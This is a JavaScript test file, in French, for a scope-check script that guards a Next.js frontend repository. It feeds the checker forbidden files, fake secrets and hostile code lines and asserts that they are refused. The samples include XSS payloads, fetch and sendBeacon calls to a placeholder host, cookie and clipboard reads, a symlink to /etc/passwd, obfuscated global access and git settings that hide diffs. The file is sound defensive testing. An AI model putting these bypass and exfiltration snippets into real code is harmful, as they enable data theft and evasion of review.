import { test } from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync, spawnSync } from 'node:child_process'
import { appendFileSync, mkdtempSync, mkdirSync, symlinkSync, writeFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

const scopeCheck = join(dirname(fileURLToPath(import.meta.url)), '..', 'scope-check.mjs')

function depotDeTest() {
  const racine = mkdtempSync(join(tmpdir(), 'perimetre-'))
  const git = (...args) => execFileSync('git', args, { cwd: racine, stdio: 'pipe' })
  git('init', '-q')
  ecrire(racine, 'veilix-frontend/app/securite/layout.tsx', 'export default function Layout({ children }) {\n  return children\n}\n')
  ecrire(racine, 'veilix-frontend/app/securite/page.tsx', 'export default function Page() {\n  return null\n}\n')
  ecrire(racine, 'veilix-frontend/app/template.tsx', 'export default function Template({ children }) {\n  return children\n}\n')
  git('add', '-A')
  git('-c', 'user.name=test', '-c', 'user.email=test@example.invalid', 'commit', '-qm', 'depart')
  return racine
}

function ecrire(racine, chemin, contenu) {
  mkdirSync(dirname(join(racine, chemin)), { recursive: true })
  writeFileSync(join(racine, chemin), contenu)
}

function controler(fichiers, preparer = () => {}, env = process.env) {
  const racine = depotDeTest()
  try {
    for (const [chemin, contenu] of Object.entries(fichiers)) ecrire(racine, chemin, contenu)
    preparer(racine)
    const resultat = spawnSync('node', [scopeCheck], { cwd: racine, encoding: 'utf8', env })
    return { code: resultat.status, sortie: resultat.stdout + resultat.stderr }
  } finally {
    rmSync(racine, { recursive: true, force: true })
  }
}

test('une page de contenu ordinaire reste dans le périmètre', () => {
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': 'export default function Page() {\n  return <h1>Guide</h1>\n}\n' })
  assert.equal(code, 0, sortie)
  assert.match(sortie, /PÉRIMÈTRE CONFORME/)
})

test('la modification des métadonnées d’un layout existant reste autorisée', () => {
  const { code, sortie } = controler({ 'veilix-frontend/app/securite/layout.tsx': 'export const metadata = { title: "Sécurité" }\nexport default function Layout({ children }) {\n  return children\n}\n' })
  assert.equal(code, 0, sortie)
})

for (const chemin of [
  'veilix-frontend/app/sante/route.ts',
  'veilix-frontend/app/(groupe)/layout.tsx',
  'veilix-frontend/app/guide/template.tsx',
  'veilix-frontend/app/middleware.ts',
  'veilix-frontend/app/instrumentation.ts',
  'veilix-frontend/app/CLAUDE.md',
  'veilix-frontend/app/guide/AGENTS.md',
  'veilix-frontend/public/.claude/settings.json',
]) {
  test(`le fichier ${chemin} est refusé`, () => {
    const { code, sortie } = controler({ [chemin]: 'contenu\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /ÉCHEC DU CONTRÔLE DE PÉRIMÈTRE/)
  })
}

for (const [nom, ligne] of [
  ['directive client', "'use client'"],
  ['appel réseau', "const r = await fetch('https://exemple.invalid/?k=1')"],
  ['balise de suivi', "navigator.sendBeacon('https://exemple.invalid', 'x')"],
]) {
  test(`le code ajouté (${nom}) est refusé dans une page`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': `${ligne}\nexport default function Page() {\n  return null\n}\n` })
    assert.equal(code, 1, sortie)
  })
}

for (const [nom, secret] of [
  ['clé Anthropic', 'sk-ant-api03-' + 'A'.repeat(20) + 'b1c2d3'],
  ['jeton GitHub', 'ghs_' + 'aB3'.repeat(12)],
  ['clé privée', '-----BEGIN OPENSSH PRIVATE KEY-----'],
  ['chaîne aléatoire longue', 'Zm9vYmFyQmF6UXV4MTIzNDU2Nzg5MEFCQ0RFRkdISUpLTE1O'],
]) {
  test(`un secret ajouté (${nom}) fait échouer le contrôle`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/public/x.txt': `${secret}\n` })
    assert.equal(code, 1, sortie)
    assert.doesNotMatch(sortie, new RegExp(secret.slice(8, 30).replace(/[+]/g, '\\+')))
  })
}

test('un texte long en minuscules avec tirets n’est pas pris pour un secret', () => {
  const { code, sortie } = controler({ 'veilix-frontend/public/x.txt': 'https://veilix.fr/comparatif/meilleurs-alias-email-pour-proteger-sa-boite-de-reception-2026\n' })
  assert.equal(code, 0, sortie)
})

const PAGE_INTERDITE = "'use client'\nexport default function Page() {\n  return <script dangerouslySetInnerHTML={{ __html: 'alert(1)' }} />\n}\n"

test('un fichier .gitattributes ne peut pas masquer le contenu ajouté', () => {
  const { code, sortie } = controler({
    'veilix-frontend/app/.gitattributes': '* -diff\n',
    'veilix-frontend/app/guide/page.tsx': PAGE_INTERDITE,
  })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /fichier caché interdit/)
  assert.match(sortie, /directive_client_serveur/)
})

test('un pilote de comparaison configuré dans le dépôt ne masque pas le contenu ajouté', () => {
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': PAGE_INTERDITE }, racine => {
    appendFileSync(join(racine, '.git', 'config'), '[diff]\n\texternal = /bin/true\n')
  })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /directive_client_serveur/)
})

test('la configuration git globale ne masque pas le contenu ajouté', () => {
  const dossier = mkdtempSync(join(tmpdir(), 'config-git-'))
  try {
    writeFileSync(join(dossier, 'config'), '[core]\n\tattributesFile = ' + join(dossier, 'attributs') + '\n')
    writeFileSync(join(dossier, 'attributs'), '* -diff\n')
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': PAGE_INTERDITE }, () => {}, { ...process.env, GIT_CONFIG_GLOBAL: join(dossier, 'config') })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /directive_client_serveur/)
  } finally {
    rmSync(dossier, { recursive: true, force: true })
  }
})

for (const chemin of [
  'veilix-frontend/app/.env.local',
  'veilix-frontend/public/.well-known/change.txt',
  'veilix-frontend/app/.npmrc',
]) {
  test(`le fichier caché ${chemin} est refusé`, () => {
    const { code, sortie } = controler({ [chemin]: 'contenu\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /fichier caché interdit/)
  })
}

test('un lien symbolique est refusé', () => {
  const { code, sortie } = controler({}, racine => {
    mkdirSync(join(racine, 'veilix-frontend/app/lien'), { recursive: true })
    symlinkSync('/etc/passwd', join(racine, 'veilix-frontend/app/lien/page.tsx'))
  })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /lien ou sous-module interdit/)
})

test('un sous-module est refusé', () => {
  const { code, sortie } = controler({}, racine => {
    const sous = join(racine, 'veilix-frontend/app/module')
    mkdirSync(sous, { recursive: true })
    const git = (...args) => execFileSync('git', args, { cwd: sous, stdio: 'pipe' })
    git('init', '-q')
    writeFileSync(join(sous, 'page.tsx'), 'export default function Page() {\n  return null\n}\n')
    git('add', '-A')
    git('-c', 'user.name=test', '-c', 'user.email=test@example.invalid', 'commit', '-qm', 'module')
  })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /lien ou sous-module interdit/)
})

for (const chemin of [
  'veilix-frontend/public/x.html',
  'veilix-frontend/public/logo.svg',
  'veilix-frontend/public/suivi.js',
  'veilix-frontend/app/guide/donnees.json',
  'veilix-frontend/app/guide/styles.css',
]) {
  test(`l’extension de ${chemin} est refusée`, () => {
    const { code, sortie } = controler({ [chemin]: '<script>alert(document.domain)</script>\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /extension interdite/)
  })
}

test('une image ajoutée reste autorisée', () => {
  const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52])
  const { code, sortie } = controler({ 'veilix-frontend/public/illustration.png': png })
  assert.equal(code, 0, sortie)
})

test('un contenu binaire dans un fichier texte est refusé', () => {
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': Buffer.from([0x00, 0x01, 0x02, 0x0a]) })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /contenu binaire/)
})

for (const [nom, ligne] of [
  ['script en ligne', "const x = <script dangerouslySetInnerHTML={{ __html: 'alert(1)' }} />"],
  ['composant Script', "import Script from 'next/script'"],
  ['balise script', "const x = <script src=\"https://exemple.invalid/a.js\" />"],
  ['lien javascript', "const x = <a href=\"javascript:alert(1)\">x</a>"],
  ['écriture HTML', "document.body.innerHTML = 'x'"],
  ['stockage du navigateur', "const v = localStorage.getItem('veilix')"],
  ['cookies', 'const c = document.cookie'],
  ['presse-papiers', 'navigator.clipboard.readText()'],
  ['module sensible', "import { api } from '@/lib/api'"],
  ['module de chiffrement', "import { decrypt } from '@/lib/crypto'"],
  ['crochet de l’espace connecté', "import { useKey } from '@/hooks/useKey'"],
  ['module Node', "import { readFileSync } from 'node:fs'"],
  ['système de fichiers', "const fs = require('fs')"],
  ['import dynamique', "const m = await import('@/lib/recovery')"],
]) {
  test(`le code ajouté (${nom}) est refusé dans une page`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': `${ligne}\nexport default function Page() {\n  return null\n}\n` })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /code interdit ajouté/)
  })
}

test('une balise script dans un fichier texte public est refusée', () => {
  const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': '<script>alert(1)</script>\n' })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /code interdit ajouté/)
})

test('les données structurées passent par le composant JsonLd', () => {
  const page = "import { JsonLd } from '@/components/JsonLd'\nexport default function Page() {\n  return <JsonLd data={{ '@type': 'WebPage' }} />\n}\n"
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': page })
  assert.equal(code, 0, sortie)
})

for (const chemin of [
  'veilix-frontend/app/guide/error.tsx',
  'veilix-frontend/app/global-error.tsx',
  'veilix-frontend/app/manifest.ts',
  'veilix-frontend/public/sw.ts',
  'veilix-frontend/app/template.tsx',
  'veilix-frontend/components/landing/SiteNav.tsx',
  'veilix-frontend/components/landing/SiteFooter.tsx',
]) {
  test(`le fichier ${chemin} est refusé même s’il existe déjà`, () => {
    const { code, sortie } = controler({ [chemin]: 'export default function X() {\n  return null\n}\n' })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /ÉCHEC DU CONTRÔLE DE PÉRIMÈTRE/)
  })
}


for (const [nom, ligne] of [
  ['Reflect sur l’objet global', "const f = Reflect.get(globalThis, 'fe' + 'tch')"],
  ['accès calculé à globalThis', "globalThis['fet' + 'ch']('https://exemple.invalid')"],
  ['accès calculé à window', "const f = window['fet' + 'ch']"],
  ['accès calculé à self', "const f = self['fet' + 'ch']"],
  ['accès calculé à global', "const f = global['fet' + 'ch']"],
  ['accès calculé à process', "const e = process['env']"],
  ['process par alias', 'const p = process'],
  ['fetch par alias', 'const f = fetch'],
  ['eval par alias', 'const v = eval'],
  ['constructeur Function', "const g = Function('return this')()"],
  ['constructeur par une fonction', 'const F = (() => {}).constructor'],
  ['prototype', 'const p = Object.getPrototypeOf(async () => {})'],
  ['minuterie avec chaîne', "setTimeout('alert(1)', 0)"],
  ['import dynamique local', "const m = await import('./donnees')"],
  ['require local', "const m = require('./donnees')"],
  ['module process', "import process from 'process'"],
  ['en-têtes de la requête', "import { headers } from 'next/headers'"],
  ['redirection serveur', "redirect('https://exemple.invalid')"],
  ['navigation du navigateur', "location.href = 'https://exemple.invalid'"],
  ['URL vers un hôte externe', "const u = new URL('https://exemple.invalid/collecte')"],
  ['URL vers un hôte qui imite veilix.fr', "const u = new URL('https://veilix.fr.exemple.invalid/')"],
  ['meta refresh en JSX', '<meta httpEquiv="refresh" content="0;url=https://exemple.invalid" />'],
  ['meta refresh en HTML', '<meta http-equiv="refresh" content="0;url=https://exemple.invalid">'],
  ['cadre intégré', 'const x = <iframe src="https://exemple.invalid" />'],
  ['formulaire', 'const x = <form action="https://exemple.invalid" />'],
  ['fermeture de script', "const t = '</script><img src=x>'"],
  ['fermeture de script en majuscules', "const t = '</SCRIPT>'"],
]) {
  test(`le contournement (${nom}) est refusé dans une page`, () => {
    const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': `${ligne}\nexport default function Page() {\n  return null\n}\n` })
    assert.equal(code, 1, sortie)
    assert.match(sortie, /code interdit ajouté/)
  })
}

test('une fermeture de script dans un fichier texte public est refusée', () => {
  const { code, sortie } = controler({ 'veilix-frontend/public/llms.txt': 'fin </script>\n' })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /code interdit ajouté/)
})

test('une URL vers veilix.fr reste autorisée', () => {
  const page = "const u = new URL('https://veilix.fr/securite')\nexport default function Page() {\n  return <a href={u.href}>Sécurité</a>\n}\n"
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': page })
  assert.equal(code, 0, sortie)
})

test('un lien vers une source externe reste autorisé', () => {
  const page = 'export default function Page() {\n  return <a href="https://www.cnil.fr/fr/cybersecurite">CNIL</a>\n}\n'
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': page })
  assert.equal(code, 0, sortie)
})

test('le composant Link et les tableaux restent autorisés', () => {
  const page = "import Link from 'next/link'\nimport { notFound } from 'next/navigation'\nconst LIGNES = [['Alias', 'Oui']]\nexport default function Page() {\n  if (!LIGNES[0]) notFound()\n  return <Link href=\"/pricing\">{LIGNES[0][0]}</Link>\n}\n"
  const { code, sortie } = controler({ 'veilix-frontend/app/guide/page.tsx': page })
  assert.equal(code, 0, sortie)
})

test('la fonction d’échappement du JSON-LD ne peut pas être modifiée', () => {
  const { code, sortie } = controler({ 'veilix-frontend/lib/seo.ts': 'export function jsonLdHtml(data: unknown): string {\n  return JSON.stringify(data)\n}\n' })
  assert.equal(code, 1, sortie)
  assert.match(sortie, /fichier interdit : veilix-frontend\/lib\/seo\.ts/)
})
